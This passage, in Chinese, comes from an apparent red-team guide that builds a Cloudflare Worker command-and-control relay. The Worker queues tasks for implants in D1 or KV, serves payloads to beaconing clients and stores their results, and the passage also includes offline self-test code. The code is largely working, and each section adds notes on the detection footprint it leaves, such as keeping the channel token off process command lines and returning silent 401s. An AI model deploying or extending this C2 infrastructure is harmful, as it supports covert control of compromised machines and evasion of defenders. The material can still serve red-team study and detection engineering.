检测/噪声：一次 `handleD1` 在 Worker 内只产生 **1 次 `env.DB.batch` 绑定调用**，但在 D1 数据面指标里会计入 `stmts.length` 条 SQL 查询（无结果时 1 条租约 UPDATE；有结果时 3 条：INSERT、状态 UPDATE、租约 UPDATE），D1 指标中的 `queries` 与 `rows_read`/`rows_written` 按语句逐条累计而非按 Worker 请求计 1。无任务时 D1 查询数仍按周期稳定出现（空轮询不省 D1 查询，只把响应压成 204）。

### 6. `worker.js`：KV 分支——轮转队列、TTL 结果键与一致性限制

本段是 `worker.js` 的第 4/5 段，实现 `handleKv`：按 `"q:" + msg.implant_id` 对应清单的 `env.TASKS.get("q:<IMPLANT_ID>", "json")` 读取队列，先把结果写入 `r:<TASK_ID>`（`expirationTtl` 取 `<TASK_TTL>`），再从队列剔除已完成任务并对剩余项做队首转队尾的轮转后写回；队列空返回 204。代码注释与块后说明同时写明最终一致、默认边缘缓存与单消费者限制。

```js
// worker.js 第 4/5 段：KV 分支轮转队列、r:<TASK_ID> 结果 TTL 与单消费者约束
// isValidTaskItem：校验 KV 队列数组中的单个元素是否为 {id, payload} 字符串结构；返回布尔值。
// 用途：操作者手工播种的队列可能混入坏项，过滤可避免坏项卡死队首导致后续任务永远取不到。
function isValidTaskItem(item) {
  return isPlainObject(item) && typeof item.id === "string" && typeof item.payload === "string";
}

// handleKv：执行 KV 分支；输入 env、cfg（taskTtl）与 msg（implant_id、可选 result）。
// 返回 { status, obj, taskId, resultStored, kvOps }；KV get/put 抛错时交上层归 503。
//
// 最终一致与单消费者限制（本卡必须保留的教学注释）：
// 1) Cloudflare Workers KV 是最终一致存储：get 默认带边缘缓存（默认 cacheTtl 为 60 秒量级），
//    写入只在写入 PoP 较快生效，其他 PoP 在缓存过期与全球传播窗口内可能读到旧的队列数组。
// 2) 本函数对 q: 队列执行「get -> 内存修改 -> put 覆盖」的读改写序列，不具备跨请求原子性：
//    两个并发消费者同时 get 到同一快照后各自 put，后写者覆盖先写者（lost update），
//    会造成同一任务重复轮转下发，或把别人刚剔除/刚写入的队列状态覆盖回去。
// 3) 因此 KV 分支只适合同一 implant_id 同一时刻只有单个活跃消费者轮询的隔离靶场；
//    r: 结果键也不保证写入后立即在其他边缘位置可读，操作者从控制台/API 读结果应容忍秒级延迟。
// 4) q: 队列键的 put 不传 expirationTtl（永不过期，需显式清理）；只有 r: 结果键带 <TASK_TTL> 过期。
async function handleKv(env, cfg, msg) {
  // 清单中的 "q:<IMPLANT_ID>" 与 "r:<TASK_ID>" 由已校验的 implant_id 与 result.task_id 拼接。
  const queueKey = "q:" + msg.implant_id;
  let kvOps = 0;
  let resultStored = false;

  if (msg.result !== undefined) {
    // 有结果先写：put("r:<TASK_ID>", JSON文本, { expirationTtl: <TASK_TTL> })。
    // expirationTtl 单位秒且必须 >=60（validateEnv 已保证 60..2592000）。
    await env.TASKS.put(
      "r:" + msg.result.task_id,
      JSON.stringify(msg.result),
      { expirationTtl: cfg.taskTtl },
    );
    kvOps += 1;
    resultStored = true;
  }

  // env.TASKS.get("q:<IMPLANT_ID>", "json")：第二参数 "json" 让 KV 自动 JSON.parse 存储文本。
  // 若键不存在返回 null；若因并发写/最终一致读到旧数组，下面按读到的快照继续处理。
  const rawQueue = await env.TASKS.get(queueKey, "json");
  kvOps += 1;

  // 非数组（未播种、被写成对象或字符串）按空队列处理；过滤结构非法的队列项。
  let queue = Array.isArray(rawQueue) ? rawQueue.filter(isValidTaskItem) : [];
  if (resultStored) {
    // 本请求已回报完成的 task_id 从队列中剔除，防止轮转机制把它再次下发形成无限循环。
    queue = queue.filter((item) => item.id !== msg.result.task_id);
  }

  if (queue.length === 0) {
    // 空队列直接 204：仅在 KV 中原本存在该键、或刚回报结果需要落盘空数组时才写回，省去无谓 KV 写配额。
    if (rawQueue !== null || resultStored) {
      await env.TASKS.put(queueKey, "[]");
      kvOps += 1;
    }
    return {
      status: 204,
      obj: null,
      taskId: msg.result ? msg.result.task_id : "",
      resultStored,
      kvOps,
    };
  }

  // 轮转队列：取出队首任务，再把它放回队尾（round-robin），使多个未完成任务按序交替下发。
  const head = queue.shift();
  queue.push(head);

  // 写回轮转后的数组覆盖 "q:<IMPLANT_ID>"；不设 expirationTtl，队列生命周期由操作者管理。
  await env.TASKS.put(queueKey, JSON.stringify(queue));
  kvOps += 1;

  // 响应给客户端的格式与 D1 分支一致 {id, payload}；head 对象本身仍是数组中的下一轮队尾。
  return {
    status: 200,
    obj: { id: head.id, payload: head.payload },
    taskId: head.id,
    resultStored,
    kvOps,
  };
}
```
条件：见卡头前提；`wrangler.toml` 已配置 `BACKEND = "kv"` 与 `[[kv_namespaces]]` 绑定 `TASKS`；`q:<IMPLANT_ID>` 须由操作者预先写入 JSON 数组（如 `wrangler kv key put --binding TASKS --local "q:lab-implant-01" '[...]'`）；同一 `implant_id` 在测试中只运行一个客户端进程。
检测/噪声：KV 每次 `get` 和 `put` 都会计入 KV 操作指标（KV `get` 读单位操作、`put` 写单位操作；KV 写配额与计费远高于普通静态缓存请求），`kv_ops` 字段把它直接暴露在 Worker 自产日志中。无任务空轮询若队列键不存在只需 1 次 `get`（0 次 `put`），空数组写回分支在队列键已存在但为空时也只多做 1 次 `put`（在 `rawQueue !== null` 分支）；高周期空轮询与频繁写回 `q:` 数组会产生明显 KV 写放大。

### 7. `worker.js`：D02 JSON Lines 日志与 `fetch` 主入口

本段是 `worker.js` 的第 5/5 段，实现 `logEvent`（输出符合 D02 第 4 节固定字段与 3 个已声明扩展字段的单行 JSON 到 `console.log`）和默认导出的 `async fetch(req, env)`。`fetch` 严格按「绑定校验 → 精确路径与方法 → 401 无日志鉴权 → Content-Type → 64 KiB 上限 → JSON 与字段校验 → D1/KV 分支」的顺序短路，非 401 的错误才写 `request.rejected` 日志，存储异常统一脱敏归 503。

```js
// worker.js 第 5/5 段：D02 JSON Lines 日志与 export default fetch 总入口
// logEvent：向 console.log 写一行紧凑 JSON（D02 固定字段 + 本卡声明的 backend/status/kv_ops 扩展字段）。
// 输入 level（INFO/WARN/ERROR）、event、rc（0..4）、msg 与可选 extra；无返回值，绝不写敏感原文。
// 统一走 console.log 并让 level 字段承载级别，保证结构化采集与自检单点捕获行为一致。
function logEvent(level, event, rc, msg, extra = {}) {
  // 构造 D02 第 4.1 节固定字段；task_id 只接受 16 位小写十六进制，否则固定空串。
  const tid = typeof extra.taskId === "string" && TASK_ID_RE.test(extra.taskId) ? extra.taskId : "";
  const record = {
    ts: new Date().toISOString(),
    level,
    component: "cfwkvd1",
    event,
    session_id: "",
    task_id: tid,
    rc,
    msg: String(msg).slice(0, 256),
  };
  // 可选标准字段 err/bytes/duration_ms 仅在提供合法值时出现，不写 null 占位。
  if (typeof extra.err === "string" && extra.err.length > 0) record.err = extra.err.slice(0, 256);
  if (Number.isInteger(extra.bytes) && extra.bytes >= 0) record.bytes = extra.bytes;
  if (Number.isInteger(extra.durationMs) && extra.durationMs >= 0) record.duration_ms = extra.durationMs;
  // 本卡声明的三个扩展字段：backend 存储分支、status HTTP 状态码、kv_ops KV 操作次数。
  if (extra.backend === "d1" || extra.backend === "kv") record.backend = extra.backend;
  if (Number.isInteger(extra.status)) record.status = extra.status;
  if (Number.isInteger(extra.kvOps) && extra.kvOps >= 0) record.kv_ops = extra.kvOps;
  // 单行 JSON.stringify 不含换行；console.log 交给 Workers 日志运行时采集。
  console.log(JSON.stringify(record));
}

// errorTypeName：只提取异常的 name（如 "Error"/"TypeError"），不读取可能含 SQL/键值的 message。
// 输入任意捕获值，返回不超过 32 字符的安全类型标签。
function errorTypeName(err) {
  // 非 Error 抛出值或无 name 属性统一回落为 "Error"，禁止 String(err) 带出异常正文。
  const raw = err && typeof err.name === "string" ? err.name : "Error";
  return raw.replace(/[^A-Za-z0-9_.-]/g, "").slice(0, 32) || "Error";
}

// export default.fetch：Workers HTTP 入口；输入 req（Request）与 env（绑定+vars+secret）。
// 返回 Response：200 任务 JSON、204 空体、401 无日志空体、4xx 校验错误、503 后端/配置异常。
export default {
  async fetch(req, env) {
    const started = Date.now();
    // 0) 绑定与配置校验先于一切：配置损坏时失败闭锁 503，绝不带着半套配置访问存储。
    const cfg = validateEnv(env);
    if (!cfg) {
      logEvent("ERROR", "worker.config_invalid", 2, "binding or var validation failed", { status: 503 });
      return jsonError(503, "E_INTERNAL", 2, "service unavailable");
    }

    // 1) 仅接受 POST <URI_PREFIX>：非 POST 或非精确路径一律 404，写 request.rejected 而非鉴权日志。
    let url = null;
    try {
      url = new URL(req.url);
    } catch {
      url = null;
    }
    if (!url || req.method !== "POST" || url.pathname !== cfg.uriPrefix) {
      logEvent("INFO", "request.rejected", 1, "method or path rejected", { status: 404, backend: cfg.backend });
      return jsonError(404, "E_NOT_FOUND", 1, "not found");
    }

    // 2) Bearer 鉴权：头缺失或格式不符直接返回 401，且绝不调用 logEvent。
    const authHeader = req.headers.get("authorization") || "";
    const bearerMatch = /^Bearer (\S+)$/i.exec(authHeader);
    if (!bearerMatch) return unauthorizedResponse();

    // 对出示令牌与环境 secret 分别算 SHA-256（Promise.all 并行），再做固定 32 字节常量时间比较。
    const [givenDigest, expectedDigest] = await Promise.all([
      sha256Bytes(bearerMatch[1]),
      sha256Bytes(env.CHANNEL_TOKEN),
    ]);
    // 摘要比较失败同样立即返回 401 空体，不落任何 console 日志、不查库、不读请求体。
    if (!constantTimeEqual32(givenDigest, expectedDigest)) return unauthorizedResponse();

    // 3) Content-Type 必须为 application/json（可带 charset 参数）。
    const mediaType = parseMediaType(req.headers.get("content-type"));
    if (mediaType !== "application/json") {
      logEvent("INFO", "request.rejected", 3, "content-type not json", { status: 400, backend: cfg.backend });
      return jsonError(400, "E_TYPE", 3, "content-type must be application/json");
    }

    // 4) 64 KiB 上限第一层：Content-Length 头为纯数字且超限直接 413，不读取请求体流。
    const clHeader = req.headers.get("content-length");
    if (clHeader !== null && /^\d+$/.test(clHeader) && Number(clHeader) > MAX_BODY_BYTES) {
      logEvent("WARN", "request.rejected", 3, "content-length over limit", { status: 413, backend: cfg.backend });
      return jsonError(413, "E_FRAME", 3, "body exceeds 65536 bytes");
    }

    // 第二层：流式累计字节数与严格 UTF-8 解码（防 chunked/虚报 Content-Length 绕过）。
    let readOut;
    try {
      readOut = await readBodyLimited(req, MAX_BODY_BYTES);
    } catch {
      // TextDecoder fatal 模式在非法 UTF-8 时抛 TypeError，统一归 E_JSON(400)。
      logEvent("INFO", "request.rejected", 3, "body invalid utf-8", { status: 400, backend: cfg.backend });
      return jsonError(400, "E_JSON", 3, "body must be valid utf-8");
    }
    if (!readOut.ok) {
      // 流累计超过 65536 字节：readBodyLimited 内部已 cancel 流。
      logEvent("WARN", "request.rejected", 3, "stream body over limit", { status: 413, backend: cfg.backend });
      return jsonError(413, "E_FRAME", 3, "body exceeds 65536 bytes");
    }

    // 5) JSON 与 implant_id/result 字段校验：失败写 request.rejected 并回对应 D02 短码。
    const parsed = parseBeaconBody(readOut.text);
    if (!parsed.ok) {
      logEvent("INFO", "request.rejected", parsed.rc, parsed.msg, { status: 400, backend: cfg.backend });
      return jsonError(400, parsed.shortCode, parsed.rc, parsed.detail);
    }
    const msg = parsed.value;

    // 6) 按 BACKEND 进入 D1 或 KV 分支；后端抛错在 catch 中脱敏并返回 503（有 Retry-After: 5）。
    try {
      const out = cfg.backend === "d1"
        ? await handleD1(env, cfg, msg)
        : await handleKv(env, cfg, msg);

      // 先记结果落库事件（只记字节数与任务 ID，不记 output/payload 正文）。
      if (out.resultStored) {
        const rLogExtra = { backend: cfg.backend, status: out.status, bytes: readOut.size };
        if (msg.result && msg.result.task_id) rLogExtra.taskId = msg.result.task_id;
        if (cfg.backend === "kv") rLogExtra.kvOps = out.kvOps;
        logEvent("INFO", "result.stored", 0, "result persisted for implant " + msg.implant_id, rLogExtra);
      }

      // 无任务：返回 204 空体与 no-store，写 poll.empty 日志（带 kv_ops 便于看 KV 空轮询开销）。
      if (out.status === 204) {
        const emptyExtra = { status: 204, backend: cfg.backend, durationMs: Date.now() - started };
        if (cfg.backend === "kv") emptyExtra.kvOps = out.kvOps;
        logEvent("INFO", "poll.empty", 0, "no pending task for implant " + msg.implant_id, emptyExtra);
        return emptyNoStoreResponse(204);
      }

      // 有任务：返回 {id, payload} JSON 并带 no-store；日志只记任务 id，不记 payload 明文。
      const leaseExtra = {
        taskId: out.taskId,
        status: 200,
        backend: cfg.backend,
        durationMs: Date.now() - started,
      };
      if (cfg.backend === "kv") leaseExtra.kvOps = out.kvOps;
      logEvent("INFO", "task.leased", 0, "task leased for implant " + msg.implant_id, leaseExtra);
      return jsonObjResponse(200, out.obj);
    } catch (err) {
      // D1/KV 抛出的 message 可能含内部细节，只把异常类型名写入脱敏 err 字段，客户端只收统一短句。
      logEvent("ERROR", "worker.backend_error", 2, "backend operation failed", {
        status: 503,
        backend: cfg.backend,
        durationMs: Date.now() - started,
        err: "E_INTERNAL: backend " + errorTypeName(err),
      });
      return jsonError(503, "E_INTERNAL", 2, "backend unavailable");
    }
  },
};
```
条件：见卡头前提；`fetch` 内假设 `validateEnv` 已确认 `env.DB` 或 `env.TASKS` 接口存在，且 `CHANNEL_TOKEN` 通过 `SECRET_RE` 校验；日志 `console.log` 是否持久化取决于 Cloudflare Workers Logs/Logpush 是否开启，未开启时只在实时追踪（`wrangler tail`）期间可见。
检测/噪声：Worker 的每次非 401 轮询都会产生 1–2 条 `console.log` 行（`result.stored` 与 `task.leased` 可能同时出现），高频轮询会放大 Workers Logs 写入量与日志计费；401 请求虽无应用日志，仍完整出现在边缘 HTTP 请求日志与 Workers Analytics 请求/状态统计中，且本函数没有任何外部 `fetch` 子请求，Worker 的出站流量只指向绑定的 KV/D1 内部服务。

### 8. `selftest.mjs`：导入、常量、受控异常、D02 日志与参数解析

本段是 `selftest.mjs` 的第 1/6 段。自检脚本仅导入 Node 内置模块 `node:fs` 与 `node:process`（其余 Web API 用 Node 20 全局对象），定义受控异常 `CheckError`（携带 D02 退出码、短码与说明）与 `assertTrue` 断言器，`emitLog` 严格按 D02 固定字段向 `stderr` 写 JSONL（组件名 `cfkvcheck`）。`parseArgs` 解析 `--help`、`--selftest`、`--config` 与 6 个非 secret 覆盖参数，并显式拒绝 `--channel-token` 防止令牌进入进程命令行。

```js
// selftest.mjs 第 1/6 段：导入、常量、受控异常、D02 日志与参数解析
// 用途：离线验证同目录 worker.js 的鉴权、限长、校验、D1 原子批与 KV 轮转/TTL 行为。
// 运行：node selftest.mjs [--selftest] [--config cskf.json] [--log-level INFO] 等。
// 边界：只用 Node.js 20+ 内置模块与全局 Web API；不联网、不监听端口、不写业务数据文件；
//       通过 data: URL 动态 import 读取到的 worker.js 源码，无需 package.json 声明 type=module。
import fs from "node:fs";
import process from "node:process";

// D02 第 5.1 节退出码常量；Worker 本身无进程退出码，这里只约束自检脚本进程。
const EXIT_OK = 0;
const EXIT_ARG = 1;
const EXIT_INTERNAL = 2;
const EXIT_VERIFY = 3;
const EXIT_PERM = 4;

// 与 worker.js 保持一致的协议常量：64 KiB 请求体上限、配置文件 1 MiB 上限。
const MAX_BODY_BYTES = 65536;
const MAX_CFG_BYTES = 1048576;

// 仅供离线内存自检使用的合成令牌：不用于任何已部署 Worker，长度 28 符合 16..256 规则。
const DEFAULT_SYNTHETIC_TOKEN = "lab-channel-token-0123456789";

// 默认测试占位值：URI_PREFIX=/api/v1、IMPLANT_ID=lab-implant-01、TASK_TTL=86400、LEASE_SEC=60。
const DEFAULT_URI_PREFIX = "/api/v1";
const DEFAULT_IMPLANT_ID = "lab-implant-01";
const DEFAULT_TASK_TTL = 86400;
const DEFAULT_LEASE_SEC = 60;

// 与 worker.js 对齐的校验正则；自检独立实现一份，避免直接调用被测模块内部私有函数自证。
const IMPLANT_ID_RE = /^[A-Za-z0-9][A-Za-z0-9_-]{7,63}$/;
const TASK_ID_RE = /^[0-9a-f]{16}$/;
const SECRET_RE = /^[A-Za-z0-9._~-]{16,256}$/;
const URI_PREFIX_RE = /^\/[A-Za-z0-9._~/-]+$/;
const LOG_LEVELS = Object.freeze({ DEBUG: 0, INFO: 1, WARN: 2, ERROR: 3 });
const LOG_STATE = { threshold: LOG_LEVELS.INFO };

// CheckError：携带 D02 退出码（0..4）、短码（E_*）与简短说明的受控异常，由 main 统一转成退出码与 fatal 日志。
class CheckError extends Error {
  constructor(code, shortCode, detail) {
    super(detail);
    this.name = "CheckError";
    this.code = code;
    this.shortCode = shortCode;
    this.detail = detail;
  }
}

// assertTrue：自检断言；cond 为假时抛退出码 3（E_VERIFY）的 CheckError，中断当前自检并报告原因。
function assertTrue(cond, detail) {
  if (!cond) throw new CheckError(EXIT_VERIFY, "E_VERIFY", "assert failed: " + detail);
}

// emitLog：按 D02 第 4 节向 stderr 写一条 JSON Lines，不新增扩展字段；低于 LOG_STATE.threshold 丢弃。
// extra 支持可选标准字段 err、bytes、duration_ms 以及合法 16 位十六进制的 taskId。
function emitLog(level, event, rc, msg, extra = {}) {
  // 低于阈值直接返回；未知级别按 ERROR 阈值处理。
  if ((LOG_LEVELS[level] ?? 3) < LOG_STATE.threshold) return;
  // task_id 严格满足 16 位十六进制，否则留空串，满足 D02 字段格式约束。
  const taskId = typeof extra.taskId === "string" && TASK_ID_RE.test(extra.taskId) ? extra.taskId : "";
  const record = {
    ts: new Date().toISOString(),
    level,
    component: "cfkvcheck",
    event,
    session_id: "",
    task_id: taskId,
    rc,
    msg: String(msg).slice(0, 256),
  };
  // 仅附加非空 err 与非负整数 bytes/duration_ms，不输出 null 字段。
  if (typeof extra.err === "string" && extra.err.length > 0) record.err = extra.err.slice(0, 256);
  if (Number.isInteger(extra.bytes) && extra.bytes >= 0) record.bytes = extra.bytes;
  if (Number.isInteger(extra.durationMs) && extra.durationMs >= 0) record.duration_ms = extra.durationMs;
  try {
    process.stderr.write(JSON.stringify(record) + "\n");
  } catch {
    // stderr 管道断开（如 head 提前关闭）不改变自检结果与退出码。
  }
}

// usage：向 stdout 打印自检脚本用法；不读配置、不访问文件或网络。
function usage() {
  process.stdout.write(
    "worker KV/D1 endpoint offline self-check (R-C2X-123)\n" +
    "  --selftest              run offline assertions (default when no flag given)\n" +
    "  --config <file>         JSON config path (or CSKF_CONFIG; default ./cskf.json)\n" +
    "  --log-level <L>         DEBUG|INFO|WARN|ERROR (or CSKF_LOG_LEVEL)\n" +
    "  --uri-prefix <p>        exact POST path, default /api/v1 (or CSKF_URI_PREFIX)\n" +
    "  --implant-id <id>       test implant id, default lab-implant-01 (or CSKF_IMPLANT_ID)\n" +
    "  --task-ttl <sec>        KV result TTL 60..2592000, default 86400 (or CSKF_TASK_TTL)\n" +
    "  --lease-sec <sec>       D1 lease seconds 1..3600, default 60 (or CSKF_LEASE_SEC)\n" +
    "  --backend <d1|kv>       preferred backend label, default d1 (or CSKF_BACKEND)\n" +
    "  secret: CSKF_CHANNEL_TOKEN env only (never --channel-token, never required offline)\n" +
    "  --help                  print this help and exit 0\n",
  );
}

// parseArgs：解析命令行参数为 opts；未知参数、缺值、CLI 数字格式错或 --channel-token 抛 E_ARG(1)。
function parseArgs(argv) {
  const opts = { help: false, selftest: false, explicitConfig: false, configPath: "", overrides: {} };
  // 顺序遍历 argv；need 取下一个非空参数并在缺失时抛 E_ARG。
  for (let i = 0; i < argv.length; i++) {
    const a = argv[i];
    const need = () => {
      if (i + 1 >= argv.length || argv[i + 1] === "") {
        throw new CheckError(EXIT_ARG, "E_ARG", a + " requires a non-empty value");
      }
      return argv[++i];
    };
    if (a === "--help") opts.help = true;
    else if (a === "--selftest") opts.selftest = true;
    else if (a === "--config") { opts.configPath = need(); opts.explicitConfig = true; }
    else if (a === "--log-level") opts.overrides.logLevel = need();
    else if (a === "--uri-prefix") opts.overrides.uriPrefix = need();
    else if (a === "--implant-id") opts.overrides.implantId = need();
    else if (a === "--backend") opts.overrides.backend = need();
    // 两个数值参数在 CLI 层只接受纯数字字符串并转 Number，范围交给统一校验函数。
    else if (a === "--task-ttl" || a === "--lease-sec") {
      const raw = need();
      if (!/^\d+$/.test(raw)) throw new CheckError(EXIT_ARG, "E_ARG", a + " must be decimal digits");
      const key = a === "--task-ttl" ? "taskTtl" : "leaseSec";
      opts.overrides[key] = Number(raw);
    // 显式禁止命令行传令牌，防止进程列表（Sysmon 1 / 4688 CommandLine）泄漏 secret。
    } else if (a === "--channel-token") {
      throw new CheckError(EXIT_ARG, "E_ARG", "--channel-token forbidden; use CSKF_CHANNEL_TOKEN");
    } else {
      throw new CheckError(EXIT_ARG, "E_ARG", "unknown argument: " + a);
    }
  }
  return opts;
}
```
条件：见卡头前提；`selftest.mjs` 须在 Node.js 20+ 下以 ESM 运行（`.mjs` 扩展名默认即 ESM），可与 `worker.js` 放同一目录；`--help` 可在未配置任何 secret 时直接执行。
检测/噪声：本段只定义常量、日志函数与参数解析；运行 `--help` 仅写 `stdout`，不产生网络连接、监听端口或文件修改。若保存脚本并执行，宿主终端可能有自身进程审计记录，脚本本身不修改系统配置。

### 9. `selftest.mjs`：严格 JSON 读取与 D02 四层配置合并

本段是 `selftest.mjs` 的第 2/6 段，实现 `readJsonConfig` 与 `loadSelfConfig`。合并优先级严格为命令行 > `CSKF_*` 环境变量 > JSON 字段 > 内置默认值；`<CHANNEL_TOKEN>` 例外地从 `CSKF_CHANNEL_TOKEN` 环境变量优先读取（也兼容未入库临时 JSON 的非空 `channel_token`），为空时回落到合成测试令牌。显式配置文件缺失退出 1（`E_ARG`），默认 `./cskf.json` 不存在跳过文件层并记 WARN，JSON 语法/编码/顶层类型错误退出 3（`E_JSON`），字段类型不符退出 3（`E_VERIFY`），范围与正则非法退出 1（`E_ARG`）。

```js
// selftest.mjs 第 2/6 段：严格 JSON 配置读取与四层合并校验
// readJsonConfig：读取并解析配置文件；输入路径与是否显式指定标志。
// 返回已解析的普通对象；默认路径不存在返回空对象并记 config.default_missing，其余失败抛受控错误。
function readJsonConfig(filePath, explicit) {
  let buf;
  try {
    // 先按原始 Buffer 读取，以便检查 1 MiB 字节上限与 UTF-8 BOM。
    buf = fs.readFileSync(filePath);
  } catch (err) {
    const code = err && err.code ? err.code : "";
    // 权限拒绝归 E_PERM(4)；显式文件不存在或指向目录归 E_ARG(1)。
    if (code === "EACCES" || code === "EPERM") {
      throw new CheckError(EXIT_PERM, "E_PERM", "config read permission denied");
    }
    if (code === "ENOENT") {
      if (explicit) throw new CheckError(EXIT_ARG, "E_ARG", "explicit config file not found");
      emitLog("WARN", "config.default_missing", 1, "default ./cskf.json missing; skip json layer");
      return {};
    }
    if (code === "EISDIR" || explicit) {
      throw new CheckError(EXIT_ARG, "E_ARG", "config path is directory or unreadable: " + code);
    }
    throw new CheckError(EXIT_ARG, "E_ARG", "config open failed: " + code);
  }
  // 超过 1 MiB、带 BOM 或非法 UTF-8 均按 D02 归 E_JSON(3)。
  if (buf.length > MAX_CFG_BYTES) throw new CheckError(3, "E_JSON", "config exceeds 1 MiB");
  if (buf.length >= 3 && buf[0] === 0xEF && buf[1] === 0xBB && buf[2] === 0xBF) {
    throw new CheckError(3, "E_JSON", "config UTF-8 BOM forbidden");
  }
  let text;
  try {
    text = new TextDecoder("utf-8", { fatal: true }).decode(buf);
  } catch {
    throw new CheckError(3, "E_JSON", "config not valid utf-8");
  }
  let parsed;
  try {
    parsed = JSON.parse(text);
  } catch {
    throw new CheckError(3, "E_JSON", "config JSON syntax error");
  }
  // 顶层必须为非 null 普通对象，数组或标量均判 E_JSON。
  if (parsed === null || typeof parsed !== "object" || Array.isArray(parsed)) {
    throw new CheckError(3, "E_JSON", "config top-level must be object");
  }
  return parsed;
}

// mergeText：按 CLI > env > JSON > fallback 合并字符串字段；JSON 值非字符串（含 null）抛 E_VERIFY(3)。
function mergeText(cliVal, envVal, jsonVal, fallback, fieldName) {
  // 环境变量空串视为未设置，与公共约定第 2.1 节一致。
  const envPresent = typeof envVal === "string" && envVal !== "";
  // 先判定 JSON 层若被采用时的类型合法性；高层已给出值时不因低层类型错误阻断（CLI 优先级最高）。
  const pickJson = cliVal === undefined && !envPresent;
  if (pickJson && jsonVal !== undefined && typeof jsonVal !== "string") {
    throw new CheckError(EXIT_VERIFY, "E_VERIFY", fieldName + " JSON field must be string");
  }
  if (cliVal !== undefined) return cliVal;
  if (envPresent) return envVal;
  if (jsonVal !== undefined) return jsonVal;
  return fallback;
}

// mergeInt：合并整型字段；非整数类型（布尔/对象/非数字字符串）抛 E_VERIFY(3)，数值越界抛 E_ARG(1)。
function mergeInt(cliVal, envVal, jsonVal, fallback, min, max, fieldName) {
  const envPresent = typeof envVal === "string" && envVal !== "";
  const raw = cliVal !== undefined ? cliVal : envPresent ? envVal : jsonVal !== undefined ? jsonVal : fallback;
  // 布尔值与对象不能直接 Number()（Number(true)=1 会掩盖配置错误），显式拒绝。
  if (typeof raw === "boolean" || raw === null || typeof raw === "object") {
    throw new CheckError(EXIT_VERIFY, "E_VERIFY", fieldName + " must be integer");
  }
  const text = String(raw).trim();
  if (!/^-?\d+$/.test(text)) throw new CheckError(EXIT_VERIFY, "E_VERIFY", fieldName + " not integer syntax");
  const n = Number(text);
  if (!Number.isSafeInteger(n) || n < min || n > max) {
    throw new CheckError(EXIT_ARG, "E_ARG", fieldName + " out of range " + min + ".." + max);
  }
  return n;
}

// loadSelfConfig：汇总四层来源并校验全部自检配置，返回规范化配置对象；副作用为更新日志阈值。
function loadSelfConfig(opts) {
  // 配置路径优先级：--config > CSKF_CONFIG > 默认 ./cskf.json；前两者任一给出即视为显式路径。
  const envCfgPath = typeof process.env.CSKF_CONFIG === "string" ? process.env.CSKF_CONFIG.trim() : "";
  const explicit = opts.explicitConfig || envCfgPath !== "";
  const cfgPath = opts.configPath || envCfgPath || "./cskf.json";
  const json = readJsonConfig(cfgPath, explicit);
  const ov = opts.overrides;

  // 依次合并 5 个文本类字段；日志级别单独校验枚举。
  const uriPrefix = mergeText(ov.uriPrefix, process.env.CSKF_URI_PREFIX, json.uri_prefix, DEFAULT_URI_PREFIX, "uri_prefix");
  const implantId = mergeText(ov.implantId, process.env.CSKF_IMPLANT_ID, json.implant_id, DEFAULT_IMPLANT_ID, "implant_id");
  const logLevel = mergeText(ov.logLevel, process.env.CSKF_LOG_LEVEL, json.log_level, "INFO", "log_level");
  const backend = mergeText(ov.backend, process.env.CSKF_BACKEND, json.backend, "d1", "backend");
  // 两个数值字段：task_ttl 60..2592000 秒，lease_sec 1..3600 秒。
  const taskTtl = mergeInt(ov.taskTtl, process.env.CSKF_TASK_TTL, json.task_ttl, DEFAULT_TASK_TTL, 60, 2592000, "task_ttl");
  const leaseSec = mergeInt(ov.leaseSec, process.env.CSKF_LEASE_SEC, json.lease_sec, DEFAULT_LEASE_SEC, 1, 3600, "lease_sec");

  // channel_token 特殊规则：CLI 已在 parseArgs 拒绝；优先 CSKF_CHANNEL_TOKEN，再非空 JSON，最后合成默认。
  let channelToken = process.env.CSKF_CHANNEL_TOKEN || "";
  if (channelToken === "") {
    if (json.channel_token !== undefined && typeof json.channel_token !== "string") {
      throw new CheckError(EXIT_VERIFY, "E_VERIFY", "channel_token JSON field must be string");
    }
    channelToken = json.channel_token || DEFAULT_SYNTHETIC_TOKEN;
  }

  // 枚举、范围、前缀、implant_id 与 secret 正则校验；任一不符归 E_ARG(1)。
  if (LOG_LEVELS[logLevel] === undefined) throw new CheckError(EXIT_ARG, "E_ARG", "log_level must be DEBUG/INFO/WARN/ERROR");
  if (backend !== "d1" && backend !== "kv") throw new CheckError(EXIT_ARG, "E_ARG", "backend must be d1 or kv");
  if (!URI_PREFIX_RE.test(uriPrefix) || uriPrefix.includes("//") || uriPrefix.length > 256) {
    throw new CheckError(EXIT_ARG, "E_ARG", "uri_prefix format invalid");
  }
  if (!IMPLANT_ID_RE.test(implantId)) throw new CheckError(EXIT_ARG, "E_ARG", "implant_id format invalid");
  if (!SECRET_RE.test(channelToken)) throw new CheckError(EXIT_ARG, "E_ARG", "channel_token format invalid");

  // 配置全部通过后再更新日志阈值并记录脱敏摘要，摘要中令牌固定显示 ***。
  LOG_STATE.threshold = LOG_LEVELS[logLevel];
  emitLog("INFO", "config.loaded", 0,
    `uri_prefix=${uriPrefix} implant=${implantId} task_ttl=${taskTtl} lease_sec=${leaseSec} log_level=${logLevel} channel_token=***`);
  return { uriPrefix, implantId, taskTtl, leaseSec, logLevel, channelToken, backend };
}
```
条件：见卡头前提；`loadSelfConfig` 只在本地读取 `--config`/`CSKF_CONFIG` 指定文件或默认 `./cskf.json`，不访问远端配置；显式 `--config` 传入不存在的路径或目录退出 1（`E_ARG`）。
检测/噪声：自检配置读取只触发本机文件读取（若配置文件落盘，可能有 EDR 文件读审计）；`config.loaded` 日志中 `channel_token` 固定写 `***`，令牌长度与内容均不输出。

### 10. `selftest.mjs`：内存 `FakeKV` 与 `FakeD1` 事务模型

本段是 `selftest.mjs` 的第 3/6 段，提供 Worker 绑定接口的最小内存实现。`FakeKV` 实现 `get(key, "json")` 与带 `expirationTtl` 检查的 `put`（复现 `<60` 秒拒绝的约束）并统计读写次数；`FakeD1` 实现 `prepare().bind()` 与 `batch()`，识别本卡使用的三条 SQL，用执行前快照 + 异常恢复快照模拟 D1 事务的「同成同败」，并统计 `batchCalls` 与实际执行的 SQL 语句条数 `queriesExecuted`，支持 `failNextBatch` 注入故障以验证回滚。

```js
// selftest.mjs 第 3/6 段：内存 FakeKV 与 FakeD1 绑定模型
// makeStmt：构造模拟 D1PreparedStatement；bind 返回携带参数的新对象，与真实 D1 的不可变绑定语义一致。
function makeStmt(sql, params = []) {
  return { sql, params, bind(...vals) { return makeStmt(sql, vals); } };
}

// FakeKV：内存 Map 模拟 Workers KV 的 get/put；记录操作计数与每个键见到的 expirationTtl。
